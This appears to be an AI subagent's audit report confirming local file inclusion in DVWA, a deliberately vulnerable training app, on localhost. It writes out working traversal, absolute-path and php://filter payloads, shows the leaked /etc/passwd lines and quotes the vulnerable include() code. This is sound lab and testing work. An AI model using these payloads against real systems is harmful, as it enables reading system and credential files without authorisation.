# H4 Independent Audit — File Inclusion (`vulnerabilities/fi/`)

**Hypothesis:** The `page` parameter at `vulnerabilities/fi/` is used to include a local file without validation, enabling local/remote file inclusion.  
**Class:** file-inclusion  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Target:** `http://localhost:4280` (security level **low**)  
**Auth:** `admin` / `password` → session cookie `PHPSESSID`; `security=low`

## Success criterion (self-defined)

HTTP 200 response body for `GET /vulnerabilities/fi/?page=<attacker-controlled-path>` must contain contents of a file that is **not** one of the intended demo files (`file1.php`–`file4.php` / `include.php`) — specifically classic markers from `/etc/passwd` (`root:x:0:0:…`).

## Procedure

1. Obtained CSRF `user_token` from `/login.php`, POSTed credentials, confirmed landing on authenticated index.
2. Confirmed security level cookie/session is **low**.
3. Baseline: `GET /vulnerabilities/fi/?page=file1.php` → 200, expected “File Inclusion / File 1” content.
4. Independent LFI payloads (own design; not copied from any prior evidence file):

### Request A — relative traversal

```http
GET /vulnerabilities/fi/?page=../../../../../../etc/passwd HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

**Response:** `HTTP/1.1 200 OK`, `Content-Type: text/html;charset=utf-8`, body size ~4219 bytes.

**Observed body fragment (embedded in the DVWA page chrome):**

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
…
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```

Markers confirmed present: `root:x:`, `daemon:`, `bin/bash`, `nologin`, `www-data`.

### Request B — absolute path

```http
GET /vulnerabilities/fi/?page=/etc/passwd HTTP/1.1
Cookie: PHPSESSID=<session>; security=low
```

**Response:** `HTTP/1.1 200 OK` with the same `root:x:0:0:root:/root:/bin/bash` content. Absolute path inclusion works under low security.

### Request C — PHP filter wrapper (source disclosure via LFI)

```http
GET /vulnerabilities/fi/?page=php://filter/convert.base64-encode/resource=file1.php
```

**Response:** 200 with a long base64 blob; decoding yields the PHP source of `file1.php` (starts with `<?php` and File Inclusion markup). Confirms the `page` value is passed into an include/stream context, not merely echoed.

### Negative control

Unauthenticated request to the same LFI URL → `302` to login (auth gate present; vuln is post-auth).

## Independent source corroboration (read-only clone)

`targets/dvwa/vulnerabilities/fi/source/low.php`:

```php
$file = $_GET[ 'page' ];
```

`targets/dvwa/vulnerabilities/fi/index.php` (after requiring the level file):

```php
if( isset( $file ) )
	include( $file );
```

At security **low**, `page` is assigned with **no** path validation/sanitization and is fed directly to `include()`. That matches the live behavior above.

## Verdict

**audited-confirmed.** Local file inclusion is reproducible right now: untrusted `page` includes arbitrary filesystem paths (and PHP stream wrappers), returning `/etc/passwd` contents in the HTTP response under `security=low`.

Remote file inclusion (RFI) was not required for this audit: the hypothesis states local/remote; LFI alone is sufficient to confirm the class and the stated sink. RFI depends on `allow_url_include` and was not needed for the success criterion used here.
